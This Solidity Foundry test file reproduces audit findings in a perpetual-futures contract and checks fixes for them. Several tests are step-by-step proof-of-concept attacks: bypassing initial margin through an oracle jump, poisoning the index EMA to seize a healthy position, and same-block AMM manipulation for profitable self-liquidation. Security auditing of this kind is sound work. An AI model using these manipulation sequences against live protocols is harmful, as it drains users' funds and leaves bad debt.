// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96, WAD} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "../../../src/libraries/Structs.sol";
import "../../../src/libraries/Errors.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";
import {IProofUpdatable} from "@strobe/beacons/src/interfaces/IProofUpdatable.sol";
import {ECDSAVerifier} from "@strobe/beacons/src/verifiers/ECDSA/ECDSAVerifier.sol";
import {IFees} from "../../../src/interfaces/modules/IFees.sol";
import {Fees} from "../../../test/mocks/Fees.sol";

/// @dev A beacon whose index() reverts — models a broken/offline outgoing oracle. Used to show J's
/// setBeacon migrates ONTO a healthy incoming beacon without ever reading the outgoing one, so a
/// reverting current beacon cannot block its own replacement (rd3-M-12, which the shipped m-05 fix
/// re-introduced by accruing through the outgoing beacon).
contract RevertingIndexBeacon is IBeacon {
    error BeaconDown();

    function index() external pure returns (uint256) {
        revert BeaconDown();
    }

    function twAvg(uint32) external pure returns (uint256) {
        revert BeaconDown();
    }

    function increaseCardinalityCap(uint16) external {}
}

/// @title Repro_Accrual
/// @notice Foundry reproductions of four "accrual"-region audit findings at the pre-audit baseline.
///         Every test is written to PASS iff the vulnerability is PRESENT at this commit.
///
/// Background on the pricing used throughout (mock modules, see test/mocks/*):
///   fairPrice(amm, index, emaAmm, emaIndex) = avg(amm, max(index + emaAmm - emaIndex, 0))
///   funding(_, emas)                        = (emas.ammPrice - emas.index) * 1e18 / 2^96
///   priceImpact bound                       = +/-10% around emaAmm (frozen when dt == 0)
/// so the live mark gives the AMM price 50% weight, and calcEmas() returns the previous EMA
/// unchanged whenever dt == 0 (same block) or snaps fully to the newest observation when
/// dt >> emaWindow. Those two facts are the root of all four findings below.
contract Repro_Accrual is Base {
    Perp internal perp;
    IBeacon internal beacon;

    uint256 internal ownerPk;
    uint256 internal beaconNonce = 1;

    function setUp() public override {
        super.setUp();
        (beacon, perp,) = deployBeaconAndPerp();
        // Base sets the beacon's ECDSA signer to `owner` (== makeAddr("owner")); recover its key
        // so this harness can publish signed beacon reports the way a relayer would.
        (, ownerPk) = makeAddrAndKey("owner");
    }

    /* ------------------------------------------------------------------ helpers */

    function _openBigMaker(uint128 liquidity) internal returns (uint256 posId) {
        address m = makeAddr("bigMaker");
        uint128 margin = 100_000e6; // dwarfs any position value -> 100% maker init ratio always satisfied
        deal(USDC, m, margin);
        vm.startPrank(m);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        posId = perp.openMaker(
            OpenMakerParams({
                holder: m,
                margin: margin,
                tickLower: TICK_LOWER, // ~40
                tickUpper: TICK_UPPER, // ~60
                liquidity: liquidity,
                maxAmt0In: type(uint256).max,
                maxAmt1In: type(uint256).max
            })
        );
        vm.stopPrank();
    }

    function _openLong(address who, uint128 margin, int256 delta) internal returns (uint256 posId) {
        deal(USDC, who, margin);
        vm.startPrank(who);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        posId = perp.openTaker(
            OpenTakerParams({holder: who, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max})
        );
        vm.stopPrank();
    }

    /// @dev Publish a signed beacon report setting index() == idx (idx is 2^96-scaled, like INITIAL_INDEX).
    function _updateBeacon(uint256 idx) internal {
        uint256[] memory measurement = new uint256[](1);
        measurement[0] = idx;
        uint256 nonce = beaconNonce++;
        bytes memory inputs = abi.encode(measurement, nonce);

        ECDSAVerifier v = ECDSAVerifier(address(IProofUpdatable(address(beacon)).verifier()));
        bytes32 digest = v.digest(measurement, nonce);
        (uint8 sv, bytes32 r, bytes32 s) = vm.sign(ownerPk, digest);
        bytes memory proof = abi.encodePacked(r, s, sv);
        IProofUpdatable(address(beacon)).update(proof, inputs);
    }

    /// @dev isHealthy() replicated for readable in-test assertions.
    function _ratioPpm(Position memory p, uint256 markX96) internal pure returns (uint256) {
        int256 perpVal = int256(p.delta.amount0()) * int256(markX96) / int256(Q96);
        uint256 val = uint256(perpVal < 0 ? -perpVal : perpVal);
        int256 equity = int256(uint256(p.margin)) + perpVal + int256(p.delta.amount1());
        if (equity <= 0) return 0;
        return uint256(equity) * 1e6 / (val + 1);
    }

    /* ================================================================== rd1-H-03 */

    /// rd1-H-03 — refreshRatesAndEmas uses post-swap price  [MECHANISM J FLIP]
    /// accrue() checkpoints the idle EMA from the PRE-swap price. At baseline, refreshRatesAndEmas() then
    /// DISCARDS that checkpoint and re-integrates the stored EMA over the same idle dt using the POST-swap
    /// price; after a long idle alpha -> 0, so the stored EMA snaps entirely onto the just-executed swap
    /// price and the next funding rate reflects a fabricated price history (assertions below, inverted).
    ///
    /// With J the swap boundary is split: refreshRatesAndEmas stores the CHECKPOINTED pre-swap EMA
    /// (snap.emas) verbatim, so the taker's own price move can no longer set the next interval's funding
    /// rate. This test now asserts the fixed behaviour — funding stays ~0 (measured: exactly 0), NOT the
    /// large post-swap premium. Reverting the J hunk (store `calcEmas(...newSpots)` instead of `newEmas`)
    /// flips it back: fpd snaps to postSwapPremium and the first assert fails.
    function test_rd1_H_03_refresh_uses_post_swap_price() public {
        _openBigMaker(1e9);

        // Idle far longer than the 15-minute EMA window at a flat AMM/index price (~50).
        vm.warp(block.timestamp + 30 days);

        // A single buy moves the AMM up. J keeps the stored ammPrice EMA weighted on the pre-swap price
        // (~50) across the whole idle window, leaving funding ~= 0. The baseline bug instead attributes
        // the post-swap price to the entire elapsed period.
        _openLong(makeAddr("trader"), 10e6, 1e6);

        (,, uint256 ammAfter,) = perp.poolState();
        int256 fpd = int256(perp.rates().fundingPerDay);

        // The premium the stored EMA WOULD encode if it snapped fully to the post-swap AMM price (baseline).
        int256 postSwapPremium = (int256(ammAfter) - int256(uint256(INITIAL_INDEX))) * int256(WAD) / int256(Q96);

        // FIXED: funding stays ~0 because the next rate is computed on the checkpointed pre-swap EMA.
        assertApproxEqAbs(fpd, int256(0), 0.01e18, "funding must stay ~0 on the checkpointed pre-swap EMA");
        // Sanity: the post-swap premium the baseline attributed to the whole idle window is large, so the
        // ~0 above is a genuine flip, not a degenerate case where both sides are small.
        assertGt(postSwapPremium, int256(0.1e18), "post-swap premium the baseline bug WOULD encode is large");
    }

    /* ================================================================== rd3-H-07 */

    /// rd3-H-07 — Transient Mark PnL Bypasses Initial Margin
    /// Right after a beacon index jump, the mark uses the new spot index while subtracting the lagging index
    /// EMA, inflating mark. openTaker() counts that transient mark PnL toward the initial-margin check, so a
    /// position that fails initial margin at the fair price opens successfully purely because of the jump.
    function test_rd3_H_07_transient_mark_pnl_bypasses_initial_margin() public {
        _openBigMaker(2e9);

        address attacker = makeAddr("attacker");
        uint128 margin = 7e6; // net-of-fees margin ~= 5.3e6: ~3.5% of a 3-perp (~150e6) position -> below 10% init
        int256 delta = 3e6;

        // Control: WITHOUT any beacon jump the exact same open is under initial margin and reverts.
        deal(USDC, attacker, margin);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        vm.expectRevert(MarginRatioTooLow.selector);
        perp.openTaker(OpenTakerParams({holder: attacker, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max}));
        vm.stopPrank();

        // Attack: jump the beacon index up in the same block (dt == 0 keeps the index EMA lagging), then the
        // identical open SUCCEEDS because transient mark PnL is credited toward initial margin.
        _updateBeacon(80 * Q96);

        deal(USDC, attacker, margin);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), margin);
        uint256 posId =
            perp.openTaker(OpenTakerParams({holder: attacker, margin: margin, perpDelta: delta, amt1Limit: type(uint256).max}));
        vm.stopPrank();
        assertEq(perp.ownerOf(posId), attacker, "attack open should have succeeded");

        // Let the index EMA converge (transient paper profit evaporates), then show the freshly opened
        // position now sits BELOW the 10% initial-margin ratio at the fair mark == AMM price. It was
        // under-collateralised from the start; only the transient mark let it through.
        vm.warp(block.timestamp + 2 hours);
        perp.touch();

        (,, uint256 ammNow,) = perp.poolState();
        uint256 ratio = _ratioPpm(perp.positions(posId), ammNow); // converged mark == AMM price
        assertLt(ratio, uint256(0.1e6), "position sits below initial margin with no adverse move (bypass)");
    }

    /* ================================================================== rd3-H-02 */

    /// rd3-H-02 — Sandwiched reports poison index EMA and enable wrongful taker backstops
    /// After idleness a relayer applies an EXTREME report over the full elapsed EMA interval (dt >> window
    /// snaps emaIndex to the extreme value) then restores a NORMAL beacon value. Because calcEmas() preserves
    /// the poisoned emaIndex at dt == 0, the mark collapses far below live oracle and AMM, and a HEALTHY long
    /// becomes backstoppable at the normal final beacon value — letting an attacker seize its NFT.
    ///
    /// ATTRIBUTION (Mechanism J does NOT close this — verified: still PASSes with the J fix applied).
    /// The poison enters at the `perp.touch()` below: the beacon has ALREADY reported the extreme index,
    /// and the perp has no checkpoint of the normal index between the 30-day idle and that report (an
    /// external beacon-value update never calls back into the market — rd3-M-11). So J's touch checkpoints
    /// the EXTREME reading over the full dt exactly as baseline does; the split-at-boundary discipline has
    /// no boundary to split on. Closing this requires (G) validating/bounding the extreme index reading
    /// before it enters the EMA — oracle liveness + index-domain — and (A) the same-block (dt==0) guard
    /// that stops the poisoned EMA from being consumed for a backstop in the same block. Left asserting the
    /// vuln and attributed to G+A rather than forced onto J.
    function test_rd3_H_02_poisoned_index_ema_enables_wrongful_backstop() public {
        _openBigMaker(1e9);

        address victim = makeAddr("victimLong");
        uint256 posId = _openLong(victim, 10e6, 0.6e6); // healthy long, ~32% margin ratio at fair price

        // Idle past the EMA window with a flat beacon.
        vm.warp(block.timestamp + 30 days);

        address attacker = makeAddr("backstopper");

        // Sanity: at the true/current prices the long is healthy, so a backstop is impossible.
        vm.prank(attacker);
        vm.expectRevert(NotLiquidatable.selector);
        perp.backstopTaker(posId, 50e6, attacker);

        // Sandwich: extreme report -> touch (poisons emaIndex to ~200), then restore the normal value.
        _updateBeacon(200 * Q96);
        perp.touch();
        _updateBeacon(INITIAL_INDEX);

        // The poisoned emaIndex is preserved (dt == 0), so mark = avg(amm, index + emaAmm - emaIndex) collapses
        // to ~amm/2. The still-healthy long is now backstoppable at the NORMAL final beacon value: the attacker
        // supplies temporary margin, seizes the NFT, and can unwind at fair prices once the EMA reconverges.
        deal(USDC, attacker, 50e6);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), 50e6);
        perp.backstopTaker(posId, 50e6, attacker);
        vm.stopPrank();

        assertEq(perp.ownerOf(posId), attacker, "healthy long was wrongfully seized via poisoned index EMA");
    }

    /* ================================================================== rd3-C-02 */

    /// rd3-C-02 — Same-block mark manipulation enables profitable atomic self-liquidation
    /// The mark gives the live AMM price 50% weight while same-block accrual (dt == 0) freezes the EMAs. An
    /// attacker inflates the AMM, withdraws collateral against the inflated mark, reverses the manipulation,
    /// and is left with an undercollateralised position it can self-liquidate.
    function test_rd3_C_02_same_block_mark_manipulation_self_liquidation() public {
        _openBigMaker(2e9);

        address attacker = makeAddr("selfLiquidator");
        // Attacker opens a healthy 3-perp long (~12% margin ratio at the fair price).
        uint256 longId = _openLong(attacker, 20e6, 3e6);

        int128 withdraw = -12e6; // stripping 12 USDC leaves the long below its 5% liquidation ratio at fair price

        // Control: before any manipulation the withdrawal drops the long under its liquidation ratio and reverts.
        vm.prank(attacker);
        vm.expectRevert(MarginRatioTooLow.selector);
        perp.adjustTaker(AdjustTakerParams({posId: longId, marginDelta: withdraw, perpDelta: 0, amt1Limit: 0}));

        // Manipulate: open a large helper long in the same block. dt == 0 freezes the EMAs, so the live mark
        // tracks the inflated AMM price.
        uint256 helperId = _openLong(makeAddr("helper"), 80e6, 4e6);

        // Same withdrawal now SUCCEEDS against the inflated mark: attacker extracts 12 USDC it could not before.
        uint256 balBefore = SafeTransferLib.balanceOf(USDC, attacker);
        vm.prank(attacker);
        perp.adjustTaker(AdjustTakerParams({posId: longId, marginDelta: withdraw, perpDelta: 0, amt1Limit: 0}));
        assertEq(SafeTransferLib.balanceOf(USDC, attacker), balBefore + 12e6, "collateral extracted against inflated mark");

        // Reverse the manipulation (helper closes). The AMM/mark return to fair value and the stripped long is
        // now liquidatable — the attacker self-liquidates and collects the liquidation reward (M-03 pays fees
        // even on insolvent liquidations), netting a profit and leaving bad debt.
        vm.prank(makeAddr("helper"));
        perp.adjustTaker(AdjustTakerParams({posId: helperId, marginDelta: 0, perpDelta: -4e6, amt1Limit: 0}));

        vm.prank(attacker);
        perp.liquidateTaker(longId, attacker, 3e6); // reverts NotLiquidatable if the position were still healthy

        Position memory closed = perp.positions(longId);
        assertEq(closed.margin, 0, "stripped long was self-liquidated");
        assertEq(int256(closed.delta.amount0()), int256(0), "long fully closed by self-liquidation");
    }

    /* ============================================ Mechanism J — config-boundary checkpoints */

    /// @dev Owner-only timelocked setter: submit then execute the exact calldata. Initial timelock is 0,
    /// so a submitted action is immediately executable.
    function _timelockedCall(bytes memory data) internal {
        vm.startPrank(FEE_RECIPIENT); // perp owner (Base deploys with owner = FEE_RECIPIENT)
        perp.submit(data);
        (bool ok, bytes memory ret) = address(perp).call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 0x20), mload(ret))
            }
        }
        vm.stopPrank();
    }

    /// rd1-M-05 / rd1-M-15 / rd3-L-17 — a module/config setter must CHECKPOINT (accrue + refresh) before
    /// switching, so the elapsed interval settles at the OUTGOING module's parameters and the new module
    /// only applies going forward. At baseline the setters are `_consumeTimelock; modules.x = new; emit`
    /// with no accrue — the idle interval is never settled and the new params apply retroactively at the
    /// next touch. This asserts the fixed behaviour; reverting J's setter body flips both assertions.
    function test_J_module_update_checkpoints_before_switching() public {
        _openBigMaker(2e9);
        _openLong(makeAddr("trader"), 50e6, 3e6); // push AMM above index -> a positive funding premium

        vm.warp(block.timestamp + 2 hours);
        perp.touch(); // let emaAmm rise above emaIndex so funding is unambiguously positive
        Rates memory r0 = perp.rates();
        assertGt(r0.fundingPerDay, int256(0), "precondition: funding positive after the price move");
        int256 cumlBefore = perp.cumulatives().fundingX96;

        // Idle a full day. Funding is lazy: nothing is settled and lastTouch is unchanged until a touch.
        vm.warp(block.timestamp + 1 days);
        assertEq(perp.rates().lastTouch, r0.lastTouch, "sanity: no checkpoint occurred during the idle day");

        // Switch the fees module through the timelock.
        _timelockedCall(abi.encodeCall(Perp.setFeesModule, (IFees(address(new Fees())))));

        // J: the setter accrued (settled the idle day at the OLD rate) BEFORE switching, then refreshed.
        assertEq(perp.rates().lastTouch, uint40(block.timestamp), "setter did not checkpoint (accrue + refresh)");
        assertGt(perp.cumulatives().fundingX96, cumlBefore, "idle funding was not settled at the old rate before switch");
    }

    /// rd3-M-12 (supersede) — J's setBeacon switches to the incoming beacon BEFORE it accrues, so the
    /// checkpoint reads the HEALTHY new beacon. A reverting/offline outgoing beacon therefore cannot block
    /// its own replacement. The shipped m-05 remediation accrued through the OUTGOING beacon first and
    /// reverts in exactly this scenario (the DoS rd3-M-12 it introduced). Also proves the checkpoint runs
    /// (lastTouch == now), which fails on the no-accrue baseline.
    function test_J_setBeacon_migrates_off_reverting_outgoing_beacon() public {
        _openBigMaker(1e9);
        _openLong(makeAddr("trader"), 20e6, 1e6);
        vm.warp(block.timestamp + 1 hours);

        // Outgoing beacon goes offline: index() reverts.
        vm.mockCallRevert(
            address(beacon), abi.encodeWithSelector(IBeacon.index.selector), abi.encodeWithSignature("BeaconDown()")
        );

        // Healthy incoming beacon in the same index domain.
        IBeacon newBeacon = deployAndRegisterBeacon(INITIAL_INDEX);

        // Would revert if the checkpoint read the (reverting) outgoing beacon; succeeds under J.
        _timelockedCall(abi.encodeCall(Perp.setBeacon, (newBeacon)));

        assertEq(perp.rates().lastTouch, uint40(block.timestamp), "setBeacon did not checkpoint on the new beacon");
    }

    /// rd2-I-03 — swapping the beacon must not blend the new beacon's spot with the OLD beacon's index-EMA
    /// history. J reseeds emaIndex to the incoming beacon's index on switch. Migrating to a beacon whose
    /// index is 2x the old one makes funding = (emaAmm ~50 - emaIndex reseeded to ~100) strongly negative;
    /// keeping the old emaIndex (~50, as the m-05 fix did) would leave funding ~0. Baseline never refreshes
    /// on setBeacon at all, so funding also stays ~0 there — both flip against this assertion.
    function test_J_setBeacon_reseeds_index_ema_no_foreign_history() public {
        _openBigMaker(1e9);
        vm.warp(block.timestamp + 2 hours);
        perp.touch(); // seed emas at the flat ~50 domain; funding ~0

        IBeacon highBeacon = deployAndRegisterBeacon(100 * Q96); // 2x the old index
        _timelockedCall(abi.encodeCall(Perp.setBeacon, (highBeacon)));

        assertLt(
            perp.rates().fundingPerDay, int256(0), "beacon switch did not reseed emaIndex to the incoming beacon"
        );
    }
}
